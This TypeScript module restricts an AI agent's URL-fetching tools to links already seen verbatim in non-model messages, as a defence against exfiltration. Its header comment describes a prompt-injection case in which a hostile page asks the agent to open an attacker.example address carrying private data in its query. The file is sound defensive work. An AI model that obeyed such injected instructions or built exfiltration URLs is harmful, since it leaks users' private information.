import type { ChatMessage } from "../openrouter";

/**
 * The links a run may open with `read_url` and `view_image`: only ones that have already
 * appeared, verbatim, somewhere the run legitimately saw them. That means what the person wrote,
 * a page or row a tool read, a search result, or a link on a page it already opened.
 *
 * The point is exfiltration. A run can read private pages and can fetch from the web, so a
 * hostile page could ask it to open `https://attacker.example/?q=<something private>`, and the
 * fetch itself would carry the secret out in its address. A model can follow a link it was
 * shown, but it can never build a new one, and an address copied verbatim from what it read
 * can't contain anything the page's author didn't already know.
 *
 * What a model wrote is never a source: its own earlier answers, a sub-agent's prompt, and a
 * message from another agent are all model-authored, so links in them don't count.
 */

const WITH_SCHEME = /\bhttps?:\/\/[^\s<>"'`|\\]+/gi;
// "example.com/docs", as people paste it: a dotted host with a real-looking last label.
const BARE =
  /(?<![@\w.-])(?:www\.)?[a-z0-9][a-z0-9-]*(?:\.[a-z0-9-]+)*\.[a-z]{2,24}(?:\/[^\s<>"'`|\\]*)?/gi;
const TRAILING = /[).,;:!?\]}*_~]+$/;
const MAX_URLS = 2000;

/**
 * What two spellings of the same address share: host, path and query, without the scheme
 * (an http link may be opened over https) or the fragment (which is never sent).
 */
export function urlKey(raw: string): string | null {
  try {
    const url = new URL(/^https?:\/\//i.test(raw) ? raw : `https://${raw}`);
    if (url.protocol !== "https:" && url.protocol !== "http:") return null;
    const path = url.pathname.replace(/\/+$/, "") || "/";
    return `${url.host.toLowerCase()}${path}${url.search}`;
  } catch {
    return null;
  }
}

export class KnownUrls {
  private readonly keys = new Set<string>();

  /** What a parked run saves, and gives back to `restore` when it resumes. */
  list(): string[] {
    return [...this.keys];
  }

  restore(keys: string[]): void {
    for (const key of keys) if (this.keys.size < MAX_URLS) this.keys.add(key);
  }

  /** Adds every address in a piece of text. */
  addText(text: unknown): void {
    if (typeof text !== "string" || !text) return;
    for (const pattern of [WITH_SCHEME, BARE])
      for (const match of text.matchAll(pattern)) this.add(match[0]);
  }

  add(raw: string): void {
    if (this.keys.size >= MAX_URLS) return;
    const trimmed = raw.replace(TRAILING, "");
    // A markdown link's address ends at its closing bracket; one with brackets of its own
    // ("…/Foo_(bar)") is kept whole as well.
    for (const candidate of new Set([trimmed, raw.replace(/[.,;:!?]+$/, "")])) {
      const key = urlKey(candidate);
      if (key) this.keys.add(key);
    }
  }

  /** The text of messages a person, a tool or the workspace wrote: never the model's own. */
  addMessages(messages: ChatMessage[] | undefined): void {
    for (const message of messages ?? []) {
      if (message.role === "assistant" || message.role === "system") continue;
      if (typeof message.content === "string") this.addText(message.content);
      else for (const part of message.content) if (part.type === "text") this.addText(part.text);
    }
  }

  has(raw: string): boolean {
    const key = urlKey(raw);
    return !!key && this.keys.has(key);
  }

  get size(): number {
    return this.keys.size;
  }
}

/** The refusal both tools give, worded so the model asks rather than tries again. */
export const UNKNOWN_URL_MESSAGE =
  "Only links that appear in this conversation, a search result or a page you have read can be opened, exactly as they were written. Don’t build or change an address; if you need a link you haven’t been given, ask the person for it.";
